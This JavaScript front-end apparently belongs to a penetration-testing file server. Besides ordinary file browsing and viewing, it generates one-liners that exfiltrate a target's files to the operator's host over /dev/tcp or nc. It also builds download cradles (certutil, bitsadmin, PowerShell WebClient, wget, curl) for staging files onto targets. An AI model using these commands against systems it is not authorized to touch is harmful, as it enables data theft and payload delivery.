let currentPath = "/";
let currentFile = null;
let viewerCurrentPath = null;
let viewerCurrentMode = "text";
let viewerOffset = 0;
let viewerHasMore = false;
let viewerLoading = false;

function makeCmdLine(cmd, container) {
  const div = document.createElement("div");
  div.className = "catch-cmd";
  div.innerHTML = "<code>" + esc(cmd) + '</code><span class="copy-tag">click to copy</span>';
  div.onclick = () => copyText(cmd);
  container.appendChild(div);
}

// === File Share ===
async function loadFiles(path) {
  currentPath = path || "/";
  pathDisplay.textContent = currentPath;
  try {
    const res = await fetch("/api/files?path=" + encodeURIComponent(currentPath));
    const data = await res.json();
    renderFiles(data.entries || []);
  } catch (e) {
    fileList.innerHTML = "<li>Error loading files</li>";
  }
}

function renderFiles(entries) {
  fileList.innerHTML = "";
  if (currentPath !== "/") {
    const li = document.createElement("li");
    li.textContent = "../";
    li.onclick = () => {
      const parent = currentPath.replace(/\/[^/]+\/?$/, "") || "/";
      loadFiles(parent);
    };
    fileList.appendChild(li);
  }
  entries.forEach((f) => {
    const li = document.createElement("li");
    const name = f.is_dir ? f.name + "/" : f.name;
    const size = f.is_dir ? "" : formatSize(f.size);
    li.innerHTML =
      "<span>" + esc(name) + '</span><span class="file-size">' + size + "</span>";
    li.dataset.name = f.name;
    if (f.is_dir) {
      li.ondblclick = () => {
        loadFiles(currentPath === "/" ? "/" + f.name : currentPath + "/" + f.name);
      };
    }
    if (!f.is_dir) {
      li.ondblclick = () => {
        const filePath = currentPath === "/" ? "/" + f.name : currentPath + "/" + f.name;
        viewFile(filePath, f.name, "text");
      };
      li.addEventListener("contextmenu", (e) => {
        e.preventDefault();
        currentFile = f.name;
        showCtxMenu(e.pageX, e.pageY, f.name);
      });
    }
    fileList.appendChild(li);
  });
}

// Upload
document.getElementById("upload-btn").onclick = () => fileInput.click();
fileInput.onchange = async () => {
  for (const file of fileInput.files) {
    const form = new FormData();
    form.append("file", file);
    await fetch("/api/files/upload?path=" + encodeURIComponent(currentPath), {
      method: "POST",
      body: form,
    });
  }
  fileInput.value = "";
  loadFiles(currentPath);
};

// New Folder
document.getElementById("newdir-btn").onclick = () => {
  const name = prompt("Folder name:");
  if (!name) return;
  const path = currentPath === "/" ? "/" + name : currentPath + "/" + name;
  fetch("/api/files/mkdir", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ path: path }),
  }).then(() => loadFiles(currentPath));
};

// Catch (receive file from target via /dev/tcp or nc)
document.getElementById("catch-btn").onclick = async () => {
  const filename = prompt("Save incoming file as:", "caught_file");
  if (!filename) return;

  const res = await fetch("/api/files/catch", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ filename: filename }),
  });
  const data = await res.json();
  const port = data.port;
  const hostname = getHostname();

  catchStatus.textContent = "Listening on :" + port + " (5 min timeout)";
  catchCmds.innerHTML = "";
  const cmds = [
    "cat /path/to/file > /dev/tcp/" + hostname + "/" + port,
    "nc " + hostname + " " + port + " < /path/to/file",
    "bash -c 'cat /path/to/file > /dev/tcp/" + hostname + "/" + port + "'",
  ];
  cmds.forEach((c) => makeCmdLine(c, catchCmds));
  catchInfo.classList.remove("hidden");
};

document.getElementById("catch-close").onclick = () => {
  catchInfo.classList.add("hidden");
};

// Path click -> root
pathDisplay.onclick = () => loadFiles("/");

// === File Viewer ===
async function viewFile(filePath, filename, mode) {
  mode = mode || "text";
  viewerCurrentPath = filePath;
  viewerCurrentMode = mode;
  viewerOffset = 0;
  viewerHasMore = false;
  viewerLoading = false;
  viewerContent.innerHTML = "";
  hexHL = [];

  viewerTitle.textContent = filename;
  viewerTextBtn.classList.toggle("active", mode === "text");
  viewerHexBtn.classList.toggle("active", mode === "hex");

  toolbar.classList.add("hidden");
  catchInfo.classList.add("hidden");
  fileList.classList.add("hidden");
  fileViewer.classList.remove("hidden");

  await loadViewerChunk();
}

async function loadViewerChunk() {
  if (viewerLoading) return;
  viewerLoading = true;

  try {
    const res = await fetch(
      "/api/files/preview?path=" + encodeURIComponent(viewerCurrentPath) +
      "&mode=" + viewerCurrentMode +
      "&offset=" + viewerOffset
    );
    const data = await res.json();

    if (viewerCurrentMode === "hex" && data.data) {
      const raw = atob(data.data);
      const bytes = new Uint8Array(raw.length);
      for (let i = 0; i < raw.length; i++) bytes[i] = raw.charCodeAt(i);
      viewerContent.insertAdjacentHTML("beforeend", buildHexHTML(bytes, data.offset));
    } else if (data.content !== undefined) {
      viewerContent.appendChild(document.createTextNode(data.content));
    }

    viewerOffset += data.read;
    viewerHasMore = data.has_more;

    if (viewerHasMore) {
      viewerInfo.textContent = formatSize(viewerOffset) + " / " + formatSize(data.size) + " — scroll for more";
    } else {
      viewerInfo.textContent = formatSize(data.size);
    }
    viewerInfo.classList.remove("hidden");
  } catch (e) {
    viewerInfo.textContent = "Error loading file";
    viewerInfo.classList.remove("hidden");
  }

  viewerLoading = false;
}

// Hex hover
viewerContent.addEventListener("mouseover", (e) => {
  const t = e.target;
  if (!t.dataset || t.dataset.i === undefined) return;
  const line = t.closest(".hex-line");
  if (!line) return;
  clearHexHL();
  const idx = t.dataset.i;
  const hb = line.querySelector('.hb[data-i="' + idx + '"]');
  const hc = line.querySelector('.hc[data-i="' + idx + '"]');
  if (hb) { hb.classList.add("hex-hl"); hexHL.push(hb); }
  if (hc) { hc.classList.add("hex-hl"); hexHL.push(hc); }
});

viewerContent.addEventListener("mouseout", (e) => {
  if (e.target.dataset && e.target.dataset.i !== undefined) clearHexHL();
});

viewerContent.addEventListener("scroll", () => {
  if (!viewerHasMore || viewerLoading) return;
  const el = viewerContent;
  if (el.scrollTop + el.clientHeight >= el.scrollHeight - 50) {
    loadViewerChunk();
  }
});

viewerBack.onclick = () => {
  fileViewer.classList.add("hidden");
  toolbar.classList.remove("hidden");
  fileList.classList.remove("hidden");
};

viewerTextBtn.onclick = () => {
  viewFile(viewerCurrentPath, viewerTitle.textContent, "text");
};

viewerHexBtn.onclick = () => {
  viewFile(viewerCurrentPath, viewerTitle.textContent, "hex");
};

// === Context Menu ===
function fileURL(path) {
  const encoded = path.split("/").map(encodeURIComponent).join("/");
  return getScheme() + "://" + getHost() + "/dl" + encoded;
}

function showCtxMenu(x, y, filename) {
  ctxMenu.style.top = y + "px";
  ctxMenu.style.left = x + "px";
  ctxMenu.style.display = "block";

  const hostname = getHostname();
  const filePath =
    currentPath === "/" ? "/" + filename : currentPath + "/" + filename;
  const url = fileURL(filePath);

  const linuxEl = document.getElementById("linux-cmds");
  linuxEl.innerHTML = "";

  const linuxHttp = [
    "wget " + url + " -O " + filename,
    "curl " + url + " -o " + filename,
    "python3 -c \"import urllib.request;urllib.request.urlretrieve('" + url + "','" + filename + "')\"",
    "python -c \"import urllib;urllib.urlretrieve('" + url + "','" + filename + "')\"",
    "php -r \"file_put_contents('" + filename + "',file_get_contents('" + url + "'));\"",
  ];

  linuxHttp.forEach((cmd) => {
    const li = document.createElement("li");
    li.textContent = cmd;
    li.title = cmd;
    li.onclick = (e) => { e.stopPropagation(); copyText(cmd); ctxMenu.style.display = "none"; };
    linuxEl.appendChild(li);
  });

  ["/dev/tcp", "nc"].forEach((tool) => {
    const li = document.createElement("li");
    li.textContent = tool + " (open port)";
    li.onclick = async (e) => {
      e.stopPropagation();
      const res = await fetch("/api/files/serve", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ path: filePath }),
      });
      const data = await res.json();
      const port = data.port;
      let cmd;
      if (tool === "/dev/tcp") {
        cmd = "cat < /dev/tcp/" + hostname + "/" + port + " > " + filename;
      } else {
        cmd = "nc " + hostname + " " + port + " > " + filename;
      }
      copyText(cmd);
      ctxMenu.style.display = "none";
    };
    linuxEl.appendChild(li);
  });

  const winEl = document.getElementById("windows-cmds");
  winEl.innerHTML = "";

  const winCmds = [
    "certutil -urlcache -split -f " + url + " " + filename,
    "powershell -c \"iwr " + url + " -OutFile " + filename + "\"",
    "powershell -c \"(New-Object Net.WebClient).DownloadFile('" + url + "','" + filename + "')\"",
    "bitsadmin /transfer n /priority high " + url + " %cd%\\" + filename,
    "powershell -c \"Start-BitsTransfer -Source '" + url + "' -Destination '" + filename + "'\"",
  ];

  winCmds.forEach((cmd) => {
    const li = document.createElement("li");
    li.textContent = cmd;
    li.title = cmd;
    li.onclick = (e) => { e.stopPropagation(); copyText(cmd); ctxMenu.style.display = "none"; };
    winEl.appendChild(li);
  });
}

document.addEventListener("click", (e) => {
  if (!e.target.closest(".context-menu")) ctxMenu.style.display = "none";
});

ctxMenu.querySelectorAll("li[data-action]").forEach((item) => {
  item.addEventListener("click", () => {
    const action = item.dataset.action;
    const filePath =
      currentPath === "/" ? "/" + currentFile : currentPath + "/" + currentFile;

    if (action === "view") {
      viewFile(filePath, currentFile, "text");
    } else if (action === "download") {
      window.open("/api/files/download?path=" + encodeURIComponent(filePath));
    } else if (action === "copy-url") {
      copyText(fileURL(filePath));
    } else if (action === "rename") {
      const newName = prompt("New name:", currentFile);
      if (!newName || newName === currentFile) return;
      const newPath =
        currentPath === "/" ? "/" + newName : currentPath + "/" + newName;
      fetch("/api/files/rename", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ old_path: filePath, new_path: newPath }),
      }).then(() => loadFiles(currentPath));
    } else if (action === "delete") {
      if (!confirm("Delete " + currentFile + "?")) return;
      fetch("/api/files?path=" + encodeURIComponent(filePath), {
        method: "DELETE",
      }).then(() => loadFiles(currentPath));
    }
    ctxMenu.style.display = "none";
  });
});

// === Init ===
loadFiles("/");
